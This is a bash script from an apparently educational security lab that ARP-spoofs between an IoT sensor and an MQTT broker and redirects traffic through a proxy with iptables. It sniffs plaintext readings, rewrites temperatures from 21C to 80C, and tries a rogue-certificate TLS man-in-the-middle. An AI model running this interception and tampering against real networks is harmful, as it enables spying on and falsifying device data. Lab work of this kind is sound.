#!/usr/bin/env bash
# TP4 Part A orchestrator. Run INSIDE the attacker container.
#
#   bash /attacker/partA.sh sniff            # plaintext: read temps, save pcap
#   bash /attacker/partA.sh modify           # plaintext: rewrite 21C -> 80C
#   bash /attacker/partA.sh tls-passthrough  # TLS: attacker can only see ciphertext
#   bash /attacker/partA.sh tls-mitm         # TLS: rogue-cert MITM (fails vs validating client)
#
# It ARP-spoofs sensor<->broker, redirects the sensor's MQTT to our proxy,
# captures a .pcap, runs for a fixed window, then cleans everything up.
set -u

MODE="${1:-sniff}"
SENSOR_IP="${SENSOR_IP:-172.30.0.11}"
BROKER_IP="${BROKER_IP:-172.30.0.10}"
DURATION="${DURATION:-16}"

# Per-mode wiring: which broker port to intercept, local proxy port, flags.
case "$MODE" in
  sniff)           TARGET=1883; PROXY=8883; MODIFY=0; TLS_MITM=0 ;;
  modify)          TARGET=1883; PROXY=8883; MODIFY=1; TLS_MITM=0 ;;
  tls-passthrough) TARGET=8883; PROXY=9999; MODIFY=0; TLS_MITM=0 ;;
  tls-mitm)        TARGET=8883; PROXY=9999; MODIFY=1; TLS_MITM=1 ;;
  *) echo "unknown mode: $MODE"; exit 1 ;;
esac
PCAP="/captures/partA_${MODE}.pcap"

echo "=== Part A [$MODE]: MITM sensor $SENSOR_IP <-> broker $BROKER_IP:$TARGET ==="

sysctl -w net.ipv4.conf.all.rp_filter=0 >/dev/null 2>&1 || true
iptables -t nat -A PREROUTING -p tcp -d "$BROKER_IP" --dport "$TARGET" \
         -j REDIRECT --to-ports "$PROXY"

cleanup() {
    echo "--- cleaning up ---"
    [ -n "${PROXY_PID:-}" ] && kill "$PROXY_PID" 2>/dev/null
    [ -n "${TCPDUMP_PID:-}" ] && kill -INT "$TCPDUMP_PID" 2>/dev/null
    [ -n "${ARP_PID:-}" ] && kill -INT "$ARP_PID" 2>/dev/null
    sleep 2
    iptables -t nat -D PREROUTING -p tcp -d "$BROKER_IP" --dport "$TARGET" \
             -j REDIRECT --to-ports "$PROXY" 2>/dev/null
    echo "--- pcap saved: $PCAP ---"
}
trap cleanup EXIT

tcpdump -i any -w "$PCAP" "tcp port $TARGET" >/dev/null 2>&1 &
TCPDUMP_PID=$!

LISTEN_PORT=$PROXY BROKER_IP=$BROKER_IP BROKER_PORT=$TARGET \
MODIFY=$MODIFY TLS_MITM=$TLS_MITM \
    python /attacker/mitm_proxy.py &
PROXY_PID=$!
sleep 1

python /attacker/arp_spoof.py "$SENSOR_IP" "$BROKER_IP" &
ARP_PID=$!

echo "=== running for ${DURATION}s ==="
sleep "$DURATION"
